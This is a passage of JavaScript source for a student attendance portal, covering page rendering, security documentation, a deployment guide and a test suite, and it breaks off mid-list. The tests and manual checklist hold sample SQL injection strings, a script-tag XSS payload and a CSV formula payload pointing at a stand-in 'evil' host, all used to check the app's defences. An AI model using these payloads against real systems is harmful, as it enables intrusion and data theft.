    return `<p class="crumb"><a href="#/courses">Courses</a> › <a href="#/report?cid=${esc(c.id)}">${esc(c.code)}</a></p><h1>${esc(c.code)} · ${esc(s.title)}</h1><p class="mut">Started ${esc(fmt(s.start))} · ${live ? '<b>Open</b>' : 'Closed'}</p>
${live ? `<div class="card"><p class="mut">Show this code to the class. It expires automatically.</p><div class="bigcode" role="status" aria-label="Attendance code">${esc(s.code)}</div><p>Expires in <b id="cd">–</b> <button class="sm sec" data-ext="1">+5 min</button> <button class="sm danger" data-close="1">Close session</button></p></div>` : ''}
<div class="grid"><div class="card"><div class="stat">${cnt.present}</div>Present</div><div class="card"><div class="stat">${cnt.late}</div>Late</div><div class="card"><div class="stat">${cnt.absent}</div>Absent</div><div class="card"><div class="stat">${cnt.excused}</div>Excused</div>${live ? `<div class="card"><div class="stat">${cnt.pending}</div>Waiting</div>` : ''}</div>
<h2>Roster</h2>${note('m')}${fbar([['status', 'Status', ['Present', 'Late', 'Absent', 'Excused', 'Waiting']]])}<div class="toolbar"><button class="sm sec" data-csv="1">${ic('download')} Export CSV</button><button class="sm sec" data-bulk="present">Mark remaining present</button><button class="sm sec" data-bulk="absent">Mark remaining absent</button><span class="mut">Change a status to correct it manually.</span></div>
<div class="card scroll"><table><thead><tr><th>Student ID</th><th>Name</th><th>Status</th><th>Recorded by</th><th>Time</th></tr></thead><tbody>${roster.map(st => { const m = markOf(db, s.id, st.id), cu = m ? m.status : ''; return `<tr data-s="${ds(st.matric, st.name)}" data-status="${cu || 'waiting'}"><td>${esc(st.matric || '')}</td><td>${esc(st.name)}</td><td><select data-m="${esc(st.id)}" aria-label="Status for ${esc(st.name)}">${cu ? '' : `<option value="" selected disabled>${live ? 'Waiting' : 'Absent (auto)'}</option>`}${STATUSES.map(x => `<option value="${x}"${x === cu ? ' selected' : ''}>${cap(x)}</option>`).join('')}</select></td><td>${m ? esc(m.by === 'self' ? 'Self check-in' : 'Lecturer') : '–'}</td><td>${m ? esc(fmt(m.t)) : '–'}</td></tr>`; }).join('') || '<tr><td colspan="5" class="mut">No students are enrolled yet.</td></tr>'}</tbody></table></div>`;
  },

  report: async (u, q) => {
    const mc = mineCourses(db, u);
    if (!mc.length) return '<h1>Reports</h1><div class="card">No courses to report on yet.</div>';
    const c = mc.find(x => x.id === (q.get('cid') || mc[0].id));
    const sel = `<div class="toolbar"><label for="cs">Course</label><select id="cs" class="grow">${mc.map(x => `<option value="${esc(x.id)}"${c && x.id === c.id ? ' selected' : ''}>${esc(x.code)} · ${esc(x.title)}</option>`).join('')}</select></div>`;
    if (!c) return '<h1>Reports</h1>' + sel + '<div class="msg err" role="alert">Course not found.</div>';
    const ss = sessOf(db, c.id).reverse(), st = studentsOf(db, c.id), L = { present: 'P', late: 'L', absent: 'A', excused: 'E', pending: '·' };
    return `<h1>Report: ${esc(c.code)}</h1>${sel}${fbar()}<div class="toolbar"><button class="sm sec" data-csv="${esc(c.id)}">${ic('download')} Export CSV</button><span class="mut">P present · L late · A absent · E excused · rates below ${MIN_RATE}% are flagged</span></div>
<div class="card scroll"><table><thead><tr><th>Student ID</th><th>Name</th>${ss.map(s => `<th class="c"><a href="#/session?id=${esc(s.id)}" title="${esc(s.title)}">${esc(fmtD(s.start))}</a></th>`).join('')}<th>Rate</th></tr></thead><tbody>${st.map(x => { const sts = ss.map(s => statusOf(db, s, x.id)), r = rateOf(sts); return `<tr data-s="${ds(x.matric, x.name)}"><td>${esc(x.matric || '')}</td><td>${esc(x.name)}</td>${sts.map(v => `<td class="c"><span class="badge st-${esc(v)}">${L[v]}</span></td>`).join('')}<td>${r.rate != null && r.rate < MIN_RATE ? '<span class="badge st-absent">' + pct(r.rate) + '</span>' : '<b>' + pct(r.rate) + '</b>'}</td></tr>`; }).join('') || '<tr><td class="mut">No students enrolled.</td></tr>'}</tbody></table></div>`;
  },

  excuses: async u => {
    const ok = x => { const s = db.sessions.find(v => v.id === x.sid); return s && canManageCourse(u, cOf(db, s.cid)); };
    const all = db.excuses.filter(ok).sort((a, b) => b.t - a.t);
    const row = (x, withBtn) => { const s = db.sessions.find(v => v.id === x.sid), c = cOf(db, s.cid), st = uOf(db, x.uid) || { name: '(deleted)' };
      return `<tr><td>${esc(st.name)}<br><span class="mut">${esc(st.matric || '')}</span></td><td>${esc(c.code)} · ${esc(s.title)}<br><span class="mut">${esc(fmt(s.start))}</span></td><td>${esc(x.reason)}</td><td>${withBtn ? `<button class="sm" data-ap="${esc(x.id)}">Approve</button> <button class="sm sec" data-rj="${esc(x.id)}">Reject</button>` : badge(x.status)}</td></tr>`; };
    const pend = all.filter(x => x.status === 'pending'), done = all.filter(x => x.status !== 'pending').slice(0, 20);
    return `<h1>Excuse requests</h1>${note('m')}<h2>Pending</h2><div class="card scroll"><table><thead><tr><th>Student</th><th>Session</th><th>Reason</th><th></th></tr></thead><tbody>${pend.map(x => row(x, true)).join('') || '<tr><td colspan="4" class="mut">Nothing waiting for review.</td></tr>'}</tbody></table></div>
<h2>Decided</h2><div class="card scroll"><table><thead><tr><th>Student</th><th>Session</th><th>Reason</th><th>Decision</th></tr></thead><tbody>${done.map(x => row(x, false)).join('') || '<tr><td colspan="4" class="mut">No decisions yet.</td></tr>'}</tbody></table></div>`;
  },

  users: async u => {
    const now = Date.now();
    return `<h1>Users</h1><form id="nu" class="card" novalidate><h3>Create an account</h3><div class="row">${field('un', 'Full name', 'text', 'maxlength="50"')}${field('ue', 'Email', 'email', 'maxlength="120"')}<div><label for="ur">Role</label><select id="ur"><option value="lecturer">Lecturer</option><option value="admin">Admin</option><option value="student">Student</option></select></div></div><div class="row">${field('um', 'Student ID (students only)', 'text', 'maxlength="20"')}${field('up', 'Temporary password', 'password', 'autocomplete="new-password" maxlength="72"')}<button type="submit">Create</button></div>${note('m')}</form>
${fbar([['role', 'Role', ['Student', 'Lecturer', 'Admin']]])}<div class="card scroll"><table><thead><tr><th>Name</th><th>Email</th><th>Student ID</th><th>Role</th><th>Status</th><th>Actions</th></tr></thead><tbody>${db.users.map(x => { const me = x.id === u.id, locked = x.lock > now;
      return `<tr data-s="${ds(x.name, x.email, x.matric)}" data-role="${esc(x.role)}"><td>${esc(x.name)}</td><td>${esc(x.email)}</td><td>${esc(x.matric || '–')}</td><td>${me ? '<span class="pill">' + esc(x.role) + '</span> <span class="mut">you</span>' : `<select data-role="${esc(x.id)}" aria-label="Role for ${esc(x.name)}">${['student', 'lecturer', 'admin'].map(r => `<option value="${r}"${r === x.role ? ' selected' : ''}>${cap(r)}</option>`).join('')}</select>`}</td><td>${!x.active ? '<span class="badge st-absent">Disabled</span>' : locked ? '<span class="badge st-late">Locked</span>' : '<span class="badge st-present">Active</span>'}</td><td>${me ? '' : `<button class="sm sec" data-rp="${esc(x.id)}">Reset password</button> <button class="sm sec" data-tg="${esc(x.id)}">${x.active ? 'Disable' : 'Enable'}</button> ${locked ? `<button class="sm sec" data-ul="${esc(x.id)}">Unlock</button> ` : ''}<button class="sm sec" data-del="${esc(x.id)}">Delete</button>`}</td></tr>`; }).join('')}</tbody></table></div>`;
  },

  students: async u => {
    const rows = studentsFor(db, u).map(x => { const o = overallFor(db, u, x.id), cs = visCourses(db, u, x.id), risk = o.rate == null ? 'no data' : o.rate < MIN_RATE ? 'at risk' : 'good';
      return `<tr data-s="${ds(x.name, x.email, x.matric)}" data-risk="${risk}"><td>${esc(x.matric || '')}</td><td>${esc(x.name)}</td><td>${esc(x.email)}</td><td>${esc(cs.map(c => c.code).join(', ') || '–')}</td><td>${o.present + o.late} / ${o.total}</td><td class="w">${prog(o.rate)}<span class="mut">${pct(o.rate)}</span></td><td><a class="btn sm ghost" href="#/student?id=${esc(x.id)}">View record</a></td></tr>`; }).join('');
    return `<h1>Students</h1><p class="mut">${u.role === 'admin' ? 'All students in the system.' : 'Students enrolled in your courses.'} Select a student to see their full attendance record.</p>${fbar([['risk', 'Standing', ['At risk', 'Good', 'No data']]])}<div class="toolbar"><button class="sm sec" data-csv="1">${ic('download')} Export CSV</button></div><div class="card scroll"><table><thead><tr><th>Student ID</th><th>Name</th><th>Email</th><th>Courses</th><th>Attended</th><th>Rate</th><th></th></tr></thead><tbody>${rows || '<tr><td colspan="7" class="mut">No students yet.</td></tr>'}</tbody></table></div>`;
  },

  student: async (u, q) => {
    const st = db.users.find(x => x.id === q.get('id') && x.role === 'student');
    if (!st || !canViewStudent(db, u, st.id)) { if (st) audit('Blocked student record access', u.email); return deny('Student not found.'); }
    const cs = visCourses(db, u, st.id), o = overallFor(db, u, st.id), hist = [];
    cs.forEach(c => sessOf(db, c.id).forEach(s => hist.push({ c, s, stt: statusOf(db, s, st.id), m: markOf(db, s.id, st.id), ex: db.excuses.filter(x => x.sid === s.id && x.uid === st.id).pop() })));
    hist.sort((a, b) => b.s.start - a.s.start);
    return `<p class="crumb"><a href="#/students">Students</a> › ${esc(st.name)}</p><h1>${esc(st.name)}</h1>
<div class="card"><p>Student ID: <b>${esc(st.matric || '–')}</b><br>Email: <b>${esc(st.email)}</b><br>Account: ${st.active ? '<span class="badge st-present">Active</span>' : '<span class="badge st-absent">Disabled</span>'} · Joined ${esc(new Date(st.created).toLocaleDateString())}</p></div>
${o.rate != null && o.rate < MIN_RATE ? `<div class="msg warn" role="alert">Overall attendance is ${o.rate}%, below the ${MIN_RATE}% requirement.</div>` : ''}
<div class="grid"><div class="card"><div class="stat">${pct(o.rate)}</div>Overall rate</div><div class="card"><div class="stat">${o.present + o.late}</div>Attended</div><div class="card"><div class="stat">${o.absent}</div>Absent</div><div class="card"><div class="stat">${o.excused}</div>Excused</div></div>
<h2>By course</h2><div class="card scroll"><table><thead><tr><th>Course</th><th>Attended</th><th>Absent</th><th>Excused</th><th>Rate</th></tr></thead><tbody>${cs.map(c => { const r = courseStat(db, st.id, c.id); return `<tr><td><b>${esc(c.code)}</b> <span class="mut">${esc(c.title)}</span></td><td>${r.present + r.late} / ${r.total}</td><td>${r.absent}</td><td>${r.excused}</td><td class="w">${prog(r.rate)}<span class="mut">${pct(r.rate)}</span></td></tr>`; }).join('') || '<tr><td colspan="5" class="mut">Not enrolled in any of your courses.</td></tr>'}</tbody></table></div>
<h2>Attendance history</h2>${fbar([['status', 'Status', ['Present', 'Late', 'Absent', 'Excused', 'Pending']]])}<div class="toolbar"><button class="sm sec" data-csv="1">${ic('download')} Export CSV</button></div><div class="card scroll"><table><thead><tr><th>Date</th><th>Course</th><th>Session</th><th>Status</th><th>Recorded by</th><th>Excuse</th><th></th></tr></thead><tbody>${hist.map(({ c, s, stt, m, ex }) => `<tr data-s="${ds(c.code, s.title, stt)}" data-status="${esc(stt)}"><td>${esc(fmt(s.start))}</td><td>${esc(c.code)}</td><td>${esc(s.title)}</td><td>${badge(stt)}</td><td>${m ? esc(m.by === 'self' ? 'Self check-in' : 'Lecturer') : '–'}</td><td>${ex ? badge(ex.status) + '<br><span class="mut">' + esc(ex.reason) + '</span>' : '–'}</td><td><a class="btn sm ghost" href="#/session?id=${esc(s.id)}">Roster</a></td></tr>`).join('') || '<tr><td colspan="7" class="mut">No sessions yet.</td></tr>'}</tbody></table></div>`;
  },

  audit: async () => `<h1>Audit log</h1><p class="mut">Most recent 200 events. Entries cannot be edited or deleted from the portal.</p>${fbar()}<div class="toolbar"><button class="sm sec" data-csv="1">${ic('download')} Export CSV</button></div><div class="card scroll"><table><thead><tr><th>Time</th><th>Event</th><th>User</th></tr></thead><tbody>${db.log.map(l => `<tr data-s="${ds(l.ev, l.who)}"><td>${esc(fmt(l.t))}</td><td>${esc(l.ev)}</td><td>${esc(l.who)}</td></tr>`).join('')}</tbody></table></div>`,

  project: async () => `<h1>Project documentation</h1><p class="mut">The security-focused parts of the Net Centric Computing project.</p><div class="grid">
<div class="card"><h3>${ic('lock')} Security measures</h3><p class="mut">Every control and how it is implemented, plus an injection lab.</p><a class="btn sm" href="#/security">Open</a></div>
<div class="card"><h3>${ic('test')} Testing</h3><p class="mut">Live automated tests and a manual test checklist.</p><a class="btn sm" href="#/testing">Open</a></div>
<div class="card"><h3>${ic('rocket')} Deployment</h3><p class="mut">Pipeline, server config, database schema and API plan.</p><a class="btn sm" href="#/deploy">Open</a></div>
<div class="card"><h3>${ic('doc')} Review</h3><p class="mut">What was built, results, limits and future work.</p><a class="btn sm" href="#/review">Open</a></div>
<div class="card"><h3>Privacy notice</h3><p class="mut">What data is collected and who can see it.</p><a class="btn sm" href="privacy.html">Open</a></div></div>`,

  security: async () => `<h1>Security measures</h1><div class="scroll card"><table><thead><tr><th>Control</th><th>How it is implemented</th></tr></thead><tbody>
<tr><td>Authentication</td><td>Login/logout with a generic error ("Invalid email or password") to prevent user enumeration; account lockout for 60 s after 5 failed attempts; disabled accounts cannot log in.</td></tr>
<tr><td>Password hashing</td><td>PBKDF2-SHA256, 150,000 iterations, random 16-byte salt per user. Plain passwords are never stored; comparison is constant-time. (Production: argon2/bcrypt on the server.)</td></tr>
<tr><td>Role-based access (RBAC)</td><td>Student, Lecturer and Admin roles. Every route <i>and every action</i> re-checks the role. Public sign-up always creates a student: the role can't be sent from the form. Admins can't demote, disable or delete the last administrator.</td></tr>
<tr><td>Object-level access (IDOR)</td><td>Students only see their own attendance. A lecturer can only open sessions, rosters, reports and excuse requests of courses assigned to them: guessing another session ID returns "not found" and is logged.</td></tr>
<tr><td>Attendance codes</td><td>6-digit codes from the browser's CSPRNG (no predictable pattern), valid only while the session is open and unexpired, matched only against courses the student is enrolled in, compared in constant time. 5 wrong guesses lock check-in for 60 s. One record per student per session.</td></tr>
<tr><td>Input validation</td><td>Allow-list checks for name, email, student ID, course code, titles, reasons and codes; length limits; select values checked against fixed lists. Invalid data is rejected before storage.</td></tr>
<tr><td>SQL injection</td><td>The production backend uses parameterised queries only (see the lab below and the schema on the Deployment page). Input is never concatenated into SQL.</td></tr>
<tr><td>XSS</td><td>All user-supplied data is HTML-escaped (<code>esc()</code>) before it is rendered; no <code>eval</code> and no inline event handlers. A strict Content-Security-Policy (<code>script-src 'self'</code>, no inline script or style) means injected code would not run even if escaping failed.</td></tr>
<tr><td>CSV / formula injection</td><td>Exported cells that start with <code>=</code>, <code>+</code>, <code>-</code> or <code>@</code> are prefixed with an apostrophe so spreadsheets treat them as text, not formulas.</td></tr>
<tr><td>Session management</td><td>Random session id in sessionStorage (cleared when the tab closes), 15-minute idle timeout that resets on activity, destroyed on logout. Production: httpOnly + Secure + SameSite cookies.</td></tr>
<tr><td>Audit trail</td><td>Logins, failed logins, lockouts, check-ins, manual changes, role changes, deletions and blocked access attempts are logged and visible to admins only. Passwords are never logged.</td></tr>
<tr><td>Privacy & data</td><td>Only salted hashes are kept; students see only their own records; a privacy notice states what is collected. Secrets live in environment variables in production.</td></tr>
<tr><td>Error handling</td><td>Users see generic error messages; details go to the console/server log only.</td></tr>
<tr><td>HTTPS / config</td><td>HTTPS + HSTS, CSP, X-Frame-Options, secure cookies, no-referrer: see the Deployment page.</td></tr></tbody></table></div>
<div class="card"><h3>${ic('flask')} Injection lab</h3><p class="mut">Pick or type a malicious string and compare an unsafe approach with the protected one.</p><label for="sample">Sample payload</label><select id="sample"><option value="0">SQL injection + XSS (combined)</option><option value="1">Classic login bypass</option><option value="2">Script tag</option><option value="3">CSV formula</option></select>${field('x', 'Input', 'text', 'maxlength="200"')}<button id="lab" type="button">Analyse</button><div id="out"></div></div>
<div class="card"><b>Honest note:</b> this demo runs fully in the browser, so data lives in your own browser storage. Client-side code can't replace a real server: the Deployment page shows how these controls move to a Node/Express + PostgreSQL backend.</div>`,

  testing: async () => `<h1>Testing</h1><p>Automated tests run live in your browser against the real validation, hashing, escaping, code and access-control functions used by this portal.</p><button id="run" type="button">${ic('play')} Run automated tests</button> <span id="sum" class="mut" aria-live="polite"></span><div class="card scroll" id="tbox"><table><thead><tr><th>Test</th><th>Expected result</th><th>Actual result</th><th>Status</th></tr></thead><tbody id="tr"></tbody></table></div>
<h2>Manual tests (run these yourself)</h2><div class="card scroll"><table><thead><tr><th>Category</th><th>Test</th><th>Expected</th><th>Status</th></tr></thead><tbody>${MANUAL.map(m => `<tr><td>${esc(m[0])}</td><td>${esc(m[1])}</td><td>${esc(m[2])}</td><td class="TBV">To verify</td></tr>`).join('')}</tbody></table></div>`,

  deploy: async () => `<h1>Deployment</h1><div class="card"><h3>Pipeline: development → live</h3><ol><li><b>Develop</b> locally (<code>npm run dev</code>), commit to Git.</li><li><b>Test</b>: run unit + security tests (<code>npm test</code>) in CI; run <code>npm audit</code>.</li><li><b>Configure</b>: set environment variables on the host. Never commit <code>.env</code>. Set <code>DEMO=false</code> in the front end so demo accounts and data are removed and first-run admin setup is used.</li><li><b>Database</b>: provision PostgreSQL, run migrations, create a least-privilege DB user.</li><li><b>Deploy</b> to a VPS/PaaS behind Nginx; point the domain's DNS A record at it.</li><li><b>HTTPS</b>: issue a certificate with Let's Encrypt (<code>certbot --nginx</code>), auto-renew.</li><li><b>Monitor</b>: logs, uptime checks, error alerts; <b>back up</b> the DB nightly.</li></ol></div>
<div class="two"><div class="card"><h3>.env (environment variables)</h3><pre>NODE_ENV=production
PORT=8000
DB_FILE=/var/lib/secureattend/attend.sqlite
# when you move to PostgreSQL + server-side auth:
DATABASE_URL=postgres://app:***@db:5432/attend
SESSION_SECRET=&lt;64 random chars&gt;
COOKIE_SECURE=true</pre></div><div class="card"><h3>Nginx security config</h3><pre>server { listen 443 ssl http2;
 server_name attend.example.edu;
 add_header Strict-Transport-Security "max-age=31536000" always;
 add_header X-Content-Type-Options nosniff;
 add_header X-Frame-Options DENY;
 add_header Referrer-Policy no-referrer;
 add_header Content-Security-Policy "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; connect-src 'self'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'";
 location / { proxy_pass http://127.0.0.1:8000; } }
server { listen 80; return 301 https://$host$request_uri; }</pre></div></div>
<div class="card"><h3>Database schema (PostgreSQL)</h3><pre>CREATE TABLE users (id UUID PRIMARY KEY, name TEXT NOT NULL, email CITEXT UNIQUE NOT NULL,
  student_id TEXT UNIQUE, role TEXT NOT NULL CHECK (role IN ('student','lecturer','admin')),
  pw_hash TEXT NOT NULL, active BOOLEAN NOT NULL DEFAULT TRUE, failed_logins INT DEFAULT 0, locked_until TIMESTAMPTZ);
CREATE TABLE courses (id UUID PRIMARY KEY, code TEXT UNIQUE NOT NULL, title TEXT NOT NULL, lecturer_id UUID REFERENCES users(id));
CREATE TABLE enrolments (course_id UUID REFERENCES courses(id) ON DELETE CASCADE, student_id UUID REFERENCES users(id) ON DELETE CASCADE, PRIMARY KEY (course_id, student_id));
CREATE TABLE sessions_class (id UUID PRIMARY KEY, course_id UUID REFERENCES courses(id) ON DELETE CASCADE, title TEXT NOT NULL,
  code_hash TEXT, starts_at TIMESTAMPTZ NOT NULL, expires_at TIMESTAMPTZ NOT NULL, closed BOOLEAN DEFAULT FALSE);
CREATE TABLE attendance (session_id UUID REFERENCES sessions_class(id) ON DELETE CASCADE, student_id UUID REFERENCES users(id) ON DELETE CASCADE,
  status TEXT NOT NULL CHECK (status IN ('present','late','absent','excused')), method TEXT NOT NULL, marked_at TIMESTAMPTZ DEFAULT now(),
  PRIMARY KEY (session_id, student_id));   -- one record per student per session
CREATE TABLE excuses (id UUID PRIMARY KEY, session_id UUID, student_id UUID, reason TEXT NOT NULL, status TEXT DEFAULT 'pending', decided_by UUID);
CREATE TABLE audit_log (id BIGSERIAL PRIMARY KEY, at TIMESTAMPTZ DEFAULT now(), actor UUID, event TEXT NOT NULL);</pre></div>
<div class="card"><h3>API plan: every route checks authentication, role <i>and</i> ownership</h3><div class="scroll"><table><thead><tr><th>Route</th><th>Who</th><th>Server-side check</th></tr></thead><tbody>
<tr><td><code>POST /api/auth/login</code></td><td>Public</td><td>Rate-limited, generic error, lockout, argon2 verify</td></tr>
<tr><td><code>POST /api/auth/register</code></td><td>Public</td><td>Validated; role forced to student; CSRF token</td></tr>
<tr><td><code>POST /api/sessions/:id/checkin</code></td><td>Student</td><td>Enrolled in course, code matches hash, not expired, unique (session, student)</td></tr>
<tr><td><code>GET /api/me/attendance</code></td><td>Student</td><td><code>WHERE student_id = $1</code> from the session, never from the request</td></tr>
<tr><td><code>POST /api/courses/:id/sessions</code></td><td>Lecturer</td><td><code>courses.lecturer_id = session user</code></td></tr>
<tr><td><code>PATCH /api/sessions/:id/attendance/:student</code></td><td>Lecturer</td><td>Owns the course; status in allow-list; audited</td></tr>
<tr><td><code>GET /api/courses/:id/report.csv</code></td><td>Lecturer / Admin</td><td>Owns the course; formula-safe cells</td></tr>
<tr><td><code>POST/PATCH/DELETE /api/users</code></td><td>Admin</td><td>Admin role; last-admin guard; audited</td></tr></tbody></table></div></div>
<div class="card"><h3>Backup, logging & monitoring</h3><ul><li>Nightly backup: <code>node deploy/backup.js</code> (SQLite <code>VACUUM INTO</code>, keeps the last 14 copies) copied to encrypted off-site storage; test a restore monthly. With PostgreSQL use <code>pg_dump</code>.</li><li>Run as a service with <code>deploy/secureattend.service</code> (systemd restarts it on failure and loads <code>.env</code>); uptime monitors can poll <code>/healthz</code>.</li><li>The server writes one log line per request (method, path, status, never bodies or passwords) and logs rejected writes.</li><li>App logs (login failures, access denied, lockouts) shipped to a log service; never log passwords or codes.</li><li>Uptime monitor + alert on 5xx spikes; <code>fail2ban</code> on repeated failed logins.</li><li>Retention job deletes attendance data after the period stated in the privacy notice.</li><li>Local demo: <code>node server.js</code> then open <code>http://localhost:8000</code> (or <code>python3 -m http.server</code> for browser-storage mode).</li></ul></div>`,

  review: async () => `<h1>Project review</h1>${[
    ['What it does', 'SecureAttend is a student attendance management system. Lecturers open class sessions with a short-lived code, students check in and track their rate, lecturers review excuses and export reports, and admins manage users, courses and the audit log.'],
    ['Features implemented', 'Public landing site with FAQ and privacy notice; SQLite database with a Node server; search and filtering on every list; a Students directory and full per-student record page for lecturers and admins; bulk marking; admin password reset; CSV export of students, records and the audit log; student registration; three roles; courses and enrolment; code-based check-in; live roster with manual correction; excuse requests and review; attendance rates with a 75% warning; per-course reports with CSV export; user management; audit log; first-run admin setup; light/dark theme; responsive, keyboard-friendly UI.'],
    ['Security measures', 'Salted PBKDF2 hashing, lockout, generic errors, role checks on routes and actions, object-level checks against ID guessing, CSPRNG expiring check-in codes with rate limiting, input validation, output escaping, CSV formula neutralising, parameterised-query design, strict CSP with no inline code, idle session timeout, audit trail, last-admin protection.'],
    ['Testing results', 'The automated suite covers validation, hashing, XSS, SQLi, RBAC, IDOR, code expiry, CSV injection, rate maths and CSP hygiene: run it on the Testing page. Manual usability, responsive, error-handling and abuse tests are listed for sign-off.'],
    ['Performance observations', 'Hashing takes roughly 100–300 ms per login, which is intentional. Pages render instantly from a local copy; changes are saved to the database about a quarter of a second later, and other devices pick them up within 4 seconds. The roster also redraws live across tabs.'],
    ['Problems encountered', 'Making check-in codes unguessable but still easy to type; stopping lecturers reaching each other\'s sessions by editing the URL; keeping two open tabs from overwriting each other\'s data (solved with read-modify-write transactions); removing inline scripts and styles so a strict CSP could be used.'],
    ['Limitations', 'The database stores what the browser sends and access checks still run in the browser, so server-side enforcement is the main gap; the whole data set is saved at once, so simultaneous writers can overwrite each other; a student can share a code with a friend (mitigated by short windows, audit and lecturer correction, but only geofencing/device checks would reduce it further); no email verification, MFA or password reset; the SQL defence is demonstrated rather than executed.'],
    ['Future improvements', 'Node/Express + PostgreSQL backend with argon2 and httpOnly cookies, CSRF tokens, MFA for staff, email verification and password reset, QR-code check-in, optional location/network checks, rate limiting at the proxy, bulk enrolment import, automated end-to-end tests.']
  ].map(([h, t]) => `<div class="card"><h3>${esc(h)}</h3><p>${esc(t)}</p></div>`).join('')}`
};

/* ---------- tests ---------- */
const TESTS = [
  ['Valid email accepted', 'true', () => String(vEmail('student@ncc.edu'))],
  ['Invalid email rejected', 'false', () => String(vEmail('bad@@mail'))],
  ['Weak password rejected', 'false', () => String(vPw('password'))],
  ['Strong password accepted', 'true', () => String(vPw('Secure#Pass1'))],
  ['Empty name rejected', 'false', () => String(vName('  '))],
  ['Valid student ID accepted', 'true', () => String(vMatric('NCC/CSC/001'))],
  ['Injected student ID rejected', 'false', () => String(vMatric("1' OR '1'='1"))],
  ['Code format: 6 digits only', 'true / false', () => vCode('123456') + ' / ' + vCode('12345a')],
  ['Same password, different salt → different hash', 'Hashes differ', async () => { const a = await hashPw('Abcdef12', newSalt()), b = await hashPw('Abcdef12', newSalt()); return a !== b ? 'Hashes differ' : 'Same'; }],
  ['Correct password verifies, wrong fails', 'true / false', async () => { const s = newSalt(), h = await hashPw('Abcdef12', s); return safeEq(h, await hashPw('Abcdef12', s)) + ' / ' + safeEq(h, await hashPw('Wrong123', s)); }],
  ['XSS payload escaped', 'No raw < or >', () => /[<>]/.test(esc('<script>alert(1)</script>')) ? 'Raw tags present' : 'No raw < or >'],
  ['SQL injection neutralised by parameters', 'Input only in params', () => { const q = paramQuery("' OR 1=1 --"); return !q.sql.includes('OR 1=1') && q.params[0].includes('OR 1=1') ? 'Input only in params' : 'Injected'; }],
  ['Student opens admin page', 'false', () => String(canAccess('student', 'admin'))],
  ['Student opens lecturer tools', 'false', () => String(canAccess('student', 'staff'))],
  ['Lecturer opens user administration', 'false', () => String(canAccess('lecturer', 'admin'))],
  ['Anonymous opens dashboard', 'false', () => String(canAccess(null, 'auth'))],
  ['Admin opens admin page', 'true', () => String(canAccess('admin', 'admin'))],
  ['Expired session rejected', 'false', () => String(sessOK({ exp: Date.now() - 1 }))],
  ['Student reads another student\'s record', 'false', () => String(canSeeStudent({ id: 'a', role: 'student' }, 'b'))],
  ['Lecturer opens another lecturer\'s course (IDOR)', 'false', () => String(canManageCourse({ id: 'l1', role: 'lecturer' }, { lid: 'l2' }))],
  ['Lecturer opens a student record outside / inside their courses', 'false / true', () => { const d = { courses: [{ id: 'c1', lid: 'l2' }], enrol: [{ cid: 'c1', sid: 's1' }] }; return canViewStudent(d, { id: 'l1', role: 'lecturer' }, 's1') + ' / ' + canViewStudent(d, { id: 'l2', role: 'lecturer' }, 's1'); }],
  ['Admin can open any student record', 'true', () => String(canViewStudent({ courses: [], enrol: [] }, { id: 'a', role: 'admin' }, 's1'))],
  ['No emoji anywhere on the page', 'true', () => String(!/\p{Extended_Pictographic}/u.test(document.body.innerText))],
  ['Sign-up cannot choose role or status', 'student / true', () => { const u = buildUser({ name: 'Ann Lee', email: 'A@B.co', matric: 'N/001', role: 'admin', active: false }); return u.role + ' / ' + u.active; }],
  ['CSV formula neutralised', 'Prefixed with apostrophe', () => csvCell('=HYPERLINK("http://evil")').startsWith('"\'=') ? 'Prefixed with apostrophe' : 'Raw formula'],
  ['200 generated codes are all valid 6-digit codes', 'true', () => String(Array.from({ length: 200 }, genCode).every(vCode))],
  ['Code: valid / expired / wrong', 'true / false / false', () => { const n = Date.now(), s = { open: true, exp: n + 6e5, code: '123456' }; return codeValid(s, '123456', n) + ' / ' + codeValid(s, '123456', n + 7e5) + ' / ' + codeValid(s, '654321', n); }],
  ['Closed session rejects its own code', 'false', () => String(codeValid({ open: false, exp: Date.now() + 6e5, code: '123456' }, '123456'))],
  ['Attendance rate: 3 attended, 1 absent, 1 excused', '75', () => String(rateOf(['present', 'late', 'present', 'absent', 'excused']).rate)],
  ['Last administrator is protected', 'true / false', () => { const d = { users: [{ id: 'a', role: 'admin', active: true }, { id: 'b', role: 'lecturer', active: true }] }, e = { users: [{ id: 'a', role: 'admin', active: true }, { id: 'c', role: 'admin', active: true }] }; return isLastAdmin(d, 'a') + ' / ' + isLastAdmin(e, 'a'); }],
  ['No inline scripts on this page', 'true', () => String([...document.scripts].every(s => s.src))],
  ['Search matches name or ID, ignoring case', 'true / false', () => { const t = 'ada okafor ncc/csc/001'; return matches(t, ' OKAFOR ', []) + ' / ' + matches(t, 'zzz', []); }],
  ['Filter dropdown must match the row value', 'true / false', () => matches('x', '', [['Late', 'late']]) + ' / ' + matches('x', '', [['Late', 'absent']])],
  ['Content-Security-Policy meta present', 'true', () => { const m = document.querySelector('meta[http-equiv="Content-Security-Policy"]'); return String(!!m && /script-src 'self'/.test(m.content) && !/unsafe-inline/.test(m.content)); }]
];
const MANUAL = [
  ['Login', 'Wrong password', 'Generic error shown'],
  ['Login', '5 wrong passwords in a row', 'Account locked for about a minute'],
  ['Registration', 'Empty field / weak password', 'Validation message shown'],
  ['Registration', 'Duplicate email or student ID', 'Rejected without detail leak'],
  ['Access control', 'Student opens #/users or #/session?id=…', 'Access denied + logged'],
  ['Access control', 'Lecturer B opens a session ID from lecturer A', '"Session not found" + logged'],
  ['Check-in', 'Enter a wrong code 5 times', 'Check-in locked for a minute'],
  ['Check-in', 'Use a code after the timer ends', 'Rejected as invalid or expired'],
  ['Check-in', 'Check in twice for the same session', 'Second attempt refused'],
  ['Security', 'Enter <script> or <img onerror> as a session title or excuse', 'Shown as text, no pop-up'],
  ['Export', 'Create a title starting with = and export CSV', 'Cell starts with an apostrophe'],
  ['Session', 'Wait 15 min idle', 'Logged out automatically'],
  ['Multi-tab', 'Open roster in tab A, check in as a student in tab B', 'Roster updates in tab A'],
  ['Responsive', 'Open at 375 px wide', 'Menu collapses, no sideways scroll'],
  ['Usability', 'Tab through forms by keyboard', 'Visible focus, logical order'],
  ['Error handling', 'Disable storage and reload', 'App still works in memory'],
  ['Error handling', 'Stop the server while the portal is open', 'Portal keeps working from browser storage; no crash'],
  ['Search/filter', 'Type part of a name in Search on Users, History or Roster; then pick a filter', 'Only matching rows stay; count updates'],
  ['Student records', 'As a lecturer open Students, search a name, open a record', 'Only students from your own courses appear, with full history'],
  ['Student records', 'As a lecturer, edit #/student?id= to a student of another lecturer', '"Student not found" + logged'],
